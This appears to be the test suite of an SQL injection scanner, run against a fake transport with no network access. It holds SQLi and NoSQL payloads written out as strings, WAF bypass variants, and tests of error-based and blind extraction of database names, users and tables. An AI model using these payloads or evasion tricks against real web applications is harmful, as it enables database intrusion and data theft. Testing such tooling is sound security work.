"""Phase 2 tests — scripted fake transport, no network."""
from __future__ import annotations

import re
import unittest
from urllib.parse import parse_qs, urlsplit

from sqli_recon.models import Point, RequestContext, Template
from sqli_recon.oob import OobInstance
from sqli_recon.render import render_template
from sqli_recon.scan import ScanOptions, Scanner, point_from_dict
from sqli_recon.transport import HttpResponse
from sqli_recon import dbms as dbmsp
from sqli_recon import waf


class FakeClient:
    def __init__(self, handler):
        self.handler = handler
        self.requests = []

    def send(self, req):
        self.requests.append(req)
        return self.handler(req)


def mk_point():
    t = Template(method="GET", url="https://example.com/item?id={{PAYLOAD}}",
                 headers=[], body=None)
    return Point(id="pt_test", request_id="req_0001", origin="observed",
                 position="query", param_path="id", original_value="1",
                 tags=["query"], synthetic=False, template=t)


def mk_ctx():
    return RequestContext(id="req_0001", source="url_list", method="GET",
                          url="https://example.com/item?id=1")


def qval(req):
    return parse_qs(urlsplit(req.url).query, keep_blank_values=True).get("id", [""])[0]


def resp(status, body, elapsed=0.01):
    return HttpResponse(status=status, headers=[], body=body, elapsed=elapsed)


class TestRender(unittest.TestCase):
    def test_query_escaping(self):
        t = Template(method="GET", url="https://x/?q={{PAYLOAD}}")
        out = render_template(t, "a b'c", "query")
        self.assertEqual(out.url, "https://x/?q=a%20b%27c")

    def test_json_escaping(self):
        t = Template(method="POST", url="https://x/", headers=[], body='{"a":"{{PAYLOAD}}"}')
        out = render_template(t, 'x"y', "json_value")
        self.assertEqual(out.body, '{"a":"x\\"y"}')

    def test_form_escaping(self):
        t = Template(method="POST", url="https://x/", headers=[], body="a={{PAYLOAD}}")
        out = render_template(t, "a b'c", "post_form")
        self.assertEqual(out.body, "a=a+b%27c")

    def test_xml_escaping(self):
        t = Template(method="POST", url="https://x/", headers=[], body="<a>{{PAYLOAD}}</a>")
        out = render_template(t, "a&b", "xml_text")
        self.assertEqual(out.body, "<a>a&amp;b</a>")

    def test_raw_json_literal(self):
        t = Template(method="POST", url="https://x/", headers=[],
                     body='{"user":"{{PAYLOAD}}"}')
        out = render_template(t, '{"$ne": null}', "json_value")
        self.assertEqual(out.body, '{"user":{"$ne":null}}')


class TestDbmsPayloads(unittest.TestCase):
    def test_time_payloads_exist_for_relational(self):
        for d in dbmsp.RELATIONAL:
            self.assertIsNotNone(dbmsp.time_payload(d, "1", "'", 5))
            self.assertIsNotNone(dbmsp.forced_error_payload(d, "1", "'", "1=1"))
            self.assertIsNotNone(dbmsp.oob_payload(d, "1", "'", "abc.host"))
        self.assertTrue(all(d in dbmsp.BOOLEAN_FINGERPRINTS for d in dbmsp.RELATIONAL))

    def test_condition_contexts_like(self):
        cs = dbmsp.condition_contexts("shoes")
        self.assertIn(("shoes%", "'"), cs)
        self.assertNotIn(("", ""), cs)
        self.assertIn(("1", ""), dbmsp.condition_contexts("1"))

    def test_snowflake_and_redshift_payloads(self):
        self.assertIsNotNone(dbmsp.forced_error_payload("snowflake", "x", "'", "1=1"))
        self.assertIsNotNone(dbmsp.forced_error_payload("redshift", "x", "'", "1=1"))
        self.assertIn("SYSTEM$WAIT", dbmsp.time_payload("snowflake", "x", "'", 5))
        self.assertIn("GENERATE_ARRAY", dbmsp.time_payload("bigquery", "x", "'", 5))
        for d in dbmsp.CLOUD_DW:
            self.assertTrue(dbmsp.CLOUD_DW_PROBES[d])

    def test_xor_polyglot(self):
        p = dbmsp.mysql_xor_polyglot(5)
        self.assertIn("sleep(5)", p)
        self.assertIn("XOR", p)

    def test_identifier_time_payloads(self):
        for d in dbmsp.RELATIONAL:
            self.assertIsNotNone(dbmsp.identifier_time_payload(d, 5))

    def test_time_cond_and_blind_exprs(self):
        for d in dbmsp.RELATIONAL:
            self.assertIsNotNone(dbmsp.time_cond_payload(d, "1", "'", "1=1", 5))
            self.assertTrue(dbmsp.blind_char_expr(d, "SELECT 1", 1))
            self.assertTrue(dbmsp.blind_len_expr(d, "SELECT 1"))

    def test_mysql_time_payload(self):
        self.assertEqual(dbmsp.time_payload("mysql", "shoes", "'", 5),
                         "shoes' AND SLEEP(5)-- -")

    def test_error_signatures(self):
        m = dbmsp.match_error_signatures(
            "You have an error in your SQL syntax; check the manual that corresponds "
            "to your MySQL server version")
        self.assertIn("mysql", m)
        self.assertEqual(dbmsp.match_error_signatures("normal page"), [])

    def test_waf_classify(self):
        block = resp(403, "Attention Required! | Cloudflare. Sorry, you have been blocked")
        self.assertEqual(waf.classify_block(block), "waf")
        challenge = resp(403, "<title>Just a moment...</title> verify you are human")
        self.assertEqual(waf.classify_block(challenge), "challenge")
        app_403 = resp(403, "forbidden")
        self.assertIsNone(waf.classify_block(app_403))

    def test_bypass_variants(self):
        vs = waf.waf_bypass_variants("1' AND SLEEP(5)-- -")
        self.assertTrue(any("/**/" in v for v in vs))
        self.assertTrue(any(v != "1' AND SLEEP(5)-- -" for v in vs))


class TestLadder(unittest.TestCase):
    def _scan(self, handler, oob_client=None, **opt_kw):
        client = FakeClient(handler)
        kwargs = dict(use_oob=False)
        kwargs.update(opt_kw)
        opts = ScanOptions(**kwargs)
        scanner = Scanner(client, opts, [mk_ctx()], oob_client=oob_client)
        return scanner.scan_point(mk_point()), client

    def test_error_based_confirmed(self):
        def handler(req):
            v = qval(req)
            if v == "1":
                return resp(200, "ok")
            if v == "1'":
                return resp(500, "You have an error in your SQL syntax; check the manual "
                                 "that corresponds to your MySQL server version")
            if v == "1' '":
                return resp(200, "ok")
            return resp(200, "other")

        res, client = self._scan(handler)
        self.assertEqual(res.state, "CONFIRMED")
        self.assertEqual(res.detection, "error_based")
        self.assertEqual(res.dbms, "mysql")
        self.assertTrue(any("repair" in e for e in res.evidence))

    def test_boolean_confirmed_and_fingerprinted(self):
        def handler(req):
            v = qval(req)
            if "foobar" in v:      # mysql fingerprint predicate
                return resp(200, "ok")
            if "1=2" in v:
                return resp(200, "no match")
            if "1=1" in v:
                return resp(200, "ok")
            return resp(200, "ok")

        res, client = self._scan(handler)
        self.assertEqual(res.state, "CONFIRMED")
        self.assertEqual(res.detection, "boolean")
        self.assertEqual(res.dbms, "mysql")

    def test_time_based_confirmed(self):
        def handler(req):
            v = qval(req)
            if "SLEEP(3)" in v:
                return resp(200, "ok", elapsed=3.5)
            return resp(200, "ok", elapsed=0.01)

        res, client = self._scan(handler, sleep=3.0)
        self.assertEqual(res.state, "CONFIRMED")
        self.assertEqual(res.detection, "time_based")
        self.assertEqual(res.dbms, "mysql")

    def test_waf_blocked_and_bypass_tried(self):
        def handler(req):
            v = qval(req)
            if v == "1":
                return resp(200, "ok")
            if "'" in v or "%27" in v:
                return resp(403, "Attention Required! | Cloudflare. "
                                 "Sorry, you have been blocked")
            return resp(200, "ok")

        res, client = self._scan(handler)
        self.assertEqual(res.state, "BLOCKED")
        self.assertTrue(any(a.note == "bypass_variant" for a in res.attempts))

    def test_challenge_state(self):
        def handler(req):
            v = qval(req)
            if v == "1":
                return resp(200, "ok")
            return resp(403, "<title>Just a moment...</title> verify you are human")

        res, client = self._scan(handler)
        self.assertEqual(res.state, "CHALLENGE")

    def test_clean(self):
        res, client = self._scan(lambda req: resp(200, "ok"))
        self.assertEqual(res.state, "CLEAN")
        self.assertIsNone(res.detection)

    def test_format_gate_blocks_confirmation(self):
        def handler(req):
            v = qval(req)
            if v == "1":
                return resp(200, "ok")
            if v in ("1'", "zz''zz", "%", "\\"):
                return resp(500, "You have an error in your SQL syntax; check the manual "
                                 "that corresponds to your MySQL server version")
            return resp(200, "ok")

        res, client = self._scan(handler)
        self.assertEqual(res.state, "FORMAT_GATE")

    def test_identifier_cast_oracle(self):
        t = Template(method="GET", url="https://example.com/items?sort={{PAYLOAD}}",
                     headers=[], body=None)
        point = Point(id="pt_ident", request_id="req_ident", origin="observed",
                      position="query", param_path="sort", original_value="price",
                      tags=["query", "identifier_param"], synthetic=False, template=t)
        ctx = RequestContext(id="req_ident", source="url_list", method="GET",
                             url="https://example.com/items?sort=price")

        def g(req):
            return parse_qs(urlsplit(req.url).query, keep_blank_values=True).get("sort", [""])[0]

        def handler(req):
            v = g(req)
            if v == "price":
                return resp(200, "ok")
            if v == "nonexistent_xyz":
                return resp(400, "invalid column")
            if "::int" in v or "CAST(" in v or "TO_NUMBER(" in v:
                return resp(500, "db error: invalid input syntax for type integer")
            return resp(200, "ok")

        client = FakeClient(handler)
        scanner = Scanner(client, ScanOptions(use_oob=False), [ctx])
        res = scanner.scan_point(point)
        self.assertEqual(res.state, "SUSPECTED")
        self.assertEqual(res.detection, "identifier_cast_oracle")

    def test_like_context_boolean(self):
        t = Template(method="GET", url="https://example.com/search?q={{PAYLOAD}}",
                     headers=[], body=None)
        point = Point(id="pt_like", request_id="req_like", origin="observed",
                      position="query", param_path="q", original_value="shoes",
                      tags=["query"], synthetic=False, template=t)
        ctx = RequestContext(id="req_like", source="url_list", method="GET",
                             url="https://example.com/search?q=shoes")

        def g(req):
            return parse_qs(urlsplit(req.url).query, keep_blank_values=True).get("q", [""])[0]

        def handler(req):
            v = g(req)
            if v == "shoes":
                return resp(200, "ok")
            if v == "shoes%' AND 1=1-- -":
                return resp(200, "ok")
            if v == "shoes%' AND 1=2-- -":
                return resp(200, "no")
            if "foobar" in v:
                return resp(200, "ok")
            return resp(200, "same")

        client = FakeClient(handler)
        scanner = Scanner(client, ScanOptions(use_oob=False), [ctx])
        res = scanner.scan_point(point)
        self.assertEqual(res.state, "CONFIRMED")
        self.assertEqual(res.detection, "boolean")
        self.assertEqual(res.dbms, "mysql")

    def test_extract_mysql_extractvalue(self):
        def handler(req):
            v = qval(req)
            if v == "1":
                return resp(200, "ok")
            if v == "1'":
                return resp(500, "You have an error in your SQL syntax; check the manual "
                                 "that corresponds to your MySQL server version")
            if v == "1' '":
                return resp(200, "ok")
            if "EXTRACTVALUE" in v and "database()" in v:
                return resp(500, "XPATH syntax error: '~testdb'")
            if "EXTRACTVALUE" in v and "version()" in v:
                return resp(500, "XPATH syntax error: '~5.7.42'")
            if "EXTRACTVALUE" in v and "user()" in v:
                return resp(500, "XPATH syntax error: '~root@localhost'")
            if "EXTRACTVALUE" in v and "information_schema" in v:
                return resp(500, "XPATH syntax error: '~users,orders'")
            return resp(200, "ok")

        client = FakeClient(handler)
        opts = ScanOptions(use_oob=False, extract=True)
        scanner = Scanner(client, opts, [mk_ctx()])
        res = scanner.scan_point(mk_point())
        self.assertEqual(res.state, "CONFIRMED")
        self.assertTrue(any("extracted database()" in e for e in res.evidence))
        self.assertTrue(any("testdb" in e for e in res.evidence))

    def test_extract_order_by_columns(self):
        def handler(req):
            v = qval(req)
            if v == "1":
                return resp(200, "ok")
            if v == "1'":
                return resp(500, "You have an error in your SQL syntax; check the manual "
                                 "that corresponds to your MySQL server version")
            if v == "1' '":
                return resp(200, "ok")
            if "ORDER BY" in v:
                m = re.search(r"ORDER BY (\d+)", v)
                if m and int(m.group(1)) > 3:
                    return resp(500, "Unknown column '4' in 'order clause'")
                return resp(200, "ok")
            return resp(200, "ok")

        client = FakeClient(handler)
        opts = ScanOptions(use_oob=False, extract=True)
        scanner = Scanner(client, opts, [mk_ctx()])
        res = scanner.scan_point(mk_point())
        self.assertEqual(res.state, "CONFIRMED")
        self.assertTrue(any("UNION column count via ORDER BY: 3" in e
                            for e in res.evidence))

    def test_extract_blind_boolean(self):
        secret = "testdb"

        def eval_cond(v):
            m = re.search(r"LENGTH\(\(SELECT database\(\)\)\)\s*>\s*(\d+)", v)
            if m:
                return len(secret) > int(m.group(1))
            m = re.search(
                r"ASCII\(SUBSTRING\(\(SELECT database\(\)\),(\d+),1\)\)\s*>\s*(\d+)", v)
            if m:
                pos, mid = int(m.group(1)), int(m.group(2))
                ch = ord(secret[pos - 1]) if pos <= len(secret) else 0
                return ch > mid
            return None

        def handler(req):
            v = qval(req)
            if "EXTRACTVALUE" in v:
                return resp(200, "ok")
            c = eval_cond(v)
            if c is True:
                return resp(200, "ok")
            if c is False:
                return resp(200, "no")
            if "foobar" in v:
                return resp(200, "ok")
            if "1=2" in v:
                return resp(200, "no")
            if "1=1" in v:
                return resp(200, "ok")
            return resp(200, "ok")

        client = FakeClient(handler)
        opts = ScanOptions(use_oob=False, extract=True)
        scanner = Scanner(client, opts, [mk_ctx()])
        res = scanner.scan_point(mk_point())
        self.assertEqual(res.state, "CONFIRMED")
        self.assertEqual(res.detection, "boolean")
        self.assertTrue(any("blind extracted" in e and "testdb" in e
                            for e in res.evidence))

    def test_user_agent_override(self):
        client = FakeClient(lambda req: resp(200, "ok"))
        opts = ScanOptions(use_oob=False, user_agent="SQLIReconTest/1.0")
        scanner = Scanner(client, opts, [mk_ctx()])
        scanner.scan_point(mk_point())
        self.assertTrue(client.requests)
        for req in client.requests:
            self.assertTrue(any(k.lower() == "user-agent" and v == "SQLIReconTest/1.0"
                                for k, v in req.headers))

    def test_oob_confirm_on_time_based(self):
        class FakeOob:
            def create_instance(self):
                return OobInstance(id="inst1", hostname="inst1.instances.httpworkbench.com")

            def wait_for_hit(self, instance_id, timeout=20.0):
                return [{"type": "dns", "address": "1.2.3.4"}]

        def handler(req):
            v = qval(req)
            if "SLEEP(3)" in v:
                return resp(200, "ok", elapsed=3.5)
            return resp(200, "ok", elapsed=0.01)

        res, client = self._scan(handler, oob_client=FakeOob(), sleep=3.0,
                                 use_oob=True)
        self.assertEqual(res.state, "CONFIRMED")
        self.assertEqual(res.detection, "time_based+oob")
        self.assertTrue(any("OOB hit" in e for e in res.evidence))


class TestNoSql(unittest.TestCase):
    def test_nosql_operator_suspected(self):
        body_template = '{"username":"{{PAYLOAD}}","password":"x"}'

        def handler(req):
            if "$ne" in (req.body or ""):
                return resp(200, "welcome")
            if "$gt" in (req.body or "") or "$regex" in (req.body or ""):
                return resp(200, "denied")
            return resp(200, "denied")

        point = Point(
            id="pt_nosql", request_id="req_nosql", origin="observed",
            position="json_value", param_path="json:username", original_value="bob",
            tags=["json"], synthetic=False,
            template=Template(method="POST", url="https://example.com/login",
                              headers=[["Content-Type", "application/json"]],
                              body=body_template),
        )
        ctx = RequestContext(
            id="req_nosql", source="burp_sitemap", method="POST",
            url="https://example.com/login",
            headers=[["Content-Type", "application/json"]],
            body='{"username":"bob","password":"x"}',
            content_type="application/json",
        )
        client = FakeClient(handler)
        scanner = Scanner(client, ScanOptions(use_oob=False), [ctx])
        res = scanner.scan_point(point)
        self.assertEqual(res.state, "SUSPECTED")
        self.assertEqual(res.detection, "nosql")
        self.assertEqual(res.dbms, "mongodb")


class TestCloudDw(unittest.TestCase):
    def test_bigquery_assert_payload(self):
        p_true = dbmsp.forced_error_payload("bigquery", "x", "'", "1=1")
        p_false = dbmsp.forced_error_payload("bigquery", "x", "'", "1=2")
        self.assertIn("IF TRUE THEN ASSERT FALSE", p_true)
        self.assertIn("IF FALSE THEN ASSERT FALSE", p_false)


class TestDriftFlags(unittest.TestCase):
    @staticmethod
    def _baseline():
        from sqli_recon.scan import Baseline
        return Baseline(status=200, length=2, body_hash="x", elapsed_median=0.5,
                        elapsed_min=0.5, elapsed_max=0.5, stable=True)

    def _scanner(self, **kw):
        opts = ScanOptions(use_oob=False, sleep=5.0, **kw)
        return Scanner(FakeClient(lambda r: resp(200, "ok")), opts, [])

    @staticmethod
    def _resp(elapsed):
        return HttpResponse(status=200, headers=[], body="ok", elapsed=elapsed)

    def test_default_window(self):
        sc = self._scanner()
        bl = self._baseline()
        self.assertFalse(sc._is_delayed(self._resp(5.2), bl))   # delta 4.7 < 4.9
        self.assertTrue(sc._is_delayed(self._resp(5.5), bl))    # delta 5.0
        self.assertTrue(sc._is_delayed(self._resp(5.9), bl))    # delta 5.4
        self.assertFalse(sc._is_delayed(self._resp(6.2), bl))   # delta 5.7 > 5.5
        self.assertTrue(sc._is_delayed(self._resp(10.6), bl))   # delta 10.1 = 2x sleep

    def test_pos_drift_and_max_time(self):
        bl = self._baseline()
        sc = self._scanner(pos_drift=1.0)
        self.assertTrue(sc._is_delayed(self._resp(6.2), bl))    # delta 5.7 <= 6.0
        sc2 = self._scanner(max_time=3.0)
        self.assertFalse(sc2._is_delayed(self._resp(6.2), bl))  # delta 5.7 > 3.0


class TestPointRoundtrip(unittest.TestCase):
    def test_dict_roundtrip(self):
        p = mk_point()
        p2 = point_from_dict(p.to_dict())
        self.assertEqual(p2.id, p.id)
        self.assertEqual(p2.template.url, p.template.url)
        self.assertEqual(p2.position, p.position)


class TestArithmeticAndContexts(unittest.TestCase):
    def test_arithmetic_confirmed(self):
        t = Template(method="GET", url="https://example.com/item?id={{PAYLOAD}}",
                     headers=[], body=None)
        point = Point(id="pt_arith", request_id="req_arith", origin="observed",
                      position="query", param_path="id", original_value="1338",
                      tags=["query"], synthetic=False, template=t)
        ctx = RequestContext(id="req_arith", source="url_list", method="GET",
                             url="https://example.com/item?id=1338")

        def g(req):
            return parse_qs(urlsplit(req.url).query, keep_blank_values=True).get("id", [""])[0]

        def handler(req):
            v = g(req)
            table = {"1336": "record-1336", "1337": "record-1337", "1338": "record-1338",
                     "1338-1": "record-1337", "1338-2": "record-1336"}
            if v in table:
                return resp(200, table[v])
            return resp(404, "not found")

        client = FakeClient(handler)
        scanner = Scanner(client, ScanOptions(use_oob=False), [ctx])
        res = scanner.scan_point(point)
        self.assertEqual(res.state, "CONFIRMED")
        self.assertEqual(res.detection, "arithmetic")
        self.assertEqual(res.payload, "1338-1")

    def test_arithmetic_negative_control_no_confirm(self):
        def handler(req):
            v = qval(req)
            if v == "1":
                return resp(200, "ok")
            return resp(404, "not found")

        client = FakeClient(handler)
        scanner = Scanner(client, ScanOptions(use_oob=False), [mk_ctx()])
        res = scanner.scan_point(mk_point())
        self.assertNotEqual(res.state, "CONFIRMED")

    def test_extended_contexts_present(self):
        cs = dbmsp.condition_contexts("1")
        self.assertIn(("1", ")"), cs)
        self.assertIn(("1", "')"), cs)
        self.assertIn(("1", '")'), cs)
        cs2 = dbmsp.condition_contexts("shoes")
        self.assertIn(("shoes", ""), cs2)

    def test_time_payloads_alternates(self):
        for d in dbmsp.RELATIONAL:
            ps = dbmsp.time_payloads(d, "1", "'", 5)
            self.assertGreaterEqual(len(ps), 2, d)
            self.assertEqual(ps[0], dbmsp.time_payload(d, "1", "'", 5))
        mysql_alts = dbmsp.time_payloads("mysql", "1", "'", 5)
        self.assertTrue(any("SELECT 1 FROM (SELECT SLEEP(5))" in p for p in mysql_alts))
        or_ps = dbmsp.time_payloads("mysql", "1", "'", 5, op="OR")
        self.assertTrue(any(" OR SLEEP(5)" in p for p in or_ps))

    def test_time_alt_fallback_when_primary_blocked(self):
        def handler(req):
            v = qval(req)
            low = v.lower()
            if "select 1 from (select sleep(5))" in low:
                return resp(200, "ok", elapsed=5.5)
            if "sleep(5)" in low:
                return resp(403, "Attention Required! | Cloudflare. "
                                 "Sorry, you have been blocked")
            return resp(200, "ok")

        client = FakeClient(handler)
        scanner = Scanner(client, ScanOptions(use_oob=False, sleep=5.0), [mk_ctx()])
        res = scanner.scan_point(mk_point())
        self.assertEqual(res.state, "CONFIRMED")
        self.assertEqual(res.detection, "time_based")
        self.assertIn("SELECT 1 FROM (SELECT SLEEP(5))", res.payload)

    def test_boolean_or_fallback_when_and_blocked(self):
        def handler(req):
            v = qval(req)
            if v == "1":
                return resp(200, "ok")
            low = v.lower()
            if ("1=1" in v or "1=2" in v or "and" in low or "&&" in low
                    or "(1)=(1)" in v or "(1)=(2)" in v):
                if " or 1=1" in low:
                    return resp(200, "ok")
                if " or 1=2" in low:
                    return resp(200, "no")
                return resp(403, "Attention Required! | Cloudflare. "
                                 "Sorry, you have been blocked")
            return resp(200, "ok")

        client = FakeClient(handler)
        scanner = Scanner(client, ScanOptions(use_oob=False), [mk_ctx()])
        res = scanner.scan_point(mk_point())
        self.assertEqual(res.state, "CONFIRMED")
        self.assertEqual(res.detection, "boolean")
        self.assertIn("OR 1=1", res.payload)


class TestLadderFixes(unittest.TestCase):
    def test_waf_block_non_terminal_reaches_time_based(self):
        def handler(req):
            v = qval(req)
            if "SLEEP(3)" in v:
                return resp(200, "ok", elapsed=3.5)
            if re.search(r"1=1|1=2|\(1\)=\(1\)|\(1\)=\(2\)|&&", v):
                return resp(403, "Attention Required! | Cloudflare. "
                                 "Sorry, you have been blocked")
            return resp(200, "ok")

        client = FakeClient(handler)
        scanner = Scanner(client, ScanOptions(use_oob=False, sleep=3.0), [mk_ctx()])
        res = scanner.scan_point(mk_point())
        self.assertEqual(res.state, "CONFIRMED")
        self.assertEqual(res.detection, "time_based")
        self.assertTrue(res.blocked)
        self.assertTrue(any(a.blocked == "waf" for a in res.attempts))

    def test_transport_error_is_error_not_clean(self):
        def handler(req):
            v = qval(req)
            if v == "1":
                return resp(200, "ok")
            return HttpResponse(status=None, headers=[], body="", elapsed=0.001,
                                error="connection refused")

        client = FakeClient(handler)
        scanner = Scanner(client, ScanOptions(use_oob=False), [mk_ctx()])
        res = scanner.scan_point(mk_point())
        self.assertEqual(res.state, "ERROR")
        self.assertTrue(any("transport error" in e for e in res.evidence))

    def test_dead_baseline_skipped(self):
        def handler(req):
            return resp(404, "not found")

        client = FakeClient(handler)
        scanner = Scanner(client, ScanOptions(use_oob=False,
                                              skip_statuses=(404, 410)), [mk_ctx()])
        res = scanner.scan_point(mk_point())
        self.assertEqual(res.state, "SKIPPED")
        self.assertEqual(len(client.requests), 2)  # baseline samples only, no payloads

    def test_expanded_bypass_variants(self):
        vs = waf.waf_bypass_variants("1' AND 1=1-- -")
        self.assertTrue(any("\t" in v for v in vs))
        self.assertTrue(any("&&" in v for v in vs))
        self.assertTrue(any("＇" in v for v in vs))
        self.assertTrue(any("(1)=(1)" in v for v in vs))
        self.assertTrue(any("#" in v for v in vs))

    def test_result_dict_roundtrip_and_load(self):
        import json
        import tempfile
        from dataclasses import asdict
        from pathlib import Path
        from sqli_recon.scan import result_from_dict, load_results_jsonl

        res, _ = TestLadder()._scan(lambda req: resp(200, "ok"))
        d = asdict(res)
        r2 = result_from_dict(d)
        self.assertEqual(r2.point_id, res.point_id)
        self.assertEqual(r2.state, res.state)
        self.assertEqual(len(r2.attempts), len(res.attempts))

        with tempfile.TemporaryDirectory(dir=Path(__file__).parent) as td:
            f = Path(td) / "scan-results.jsonl"
            f.write_text(json.dumps(d) + "\n" + '{"point_id": "truncated')
            loaded = load_results_jsonl(f)
        self.assertIn(res.point_id, loaded)
        self.assertEqual(loaded[res.point_id].state, res.state)


if __name__ == "__main__":
    unittest.main()
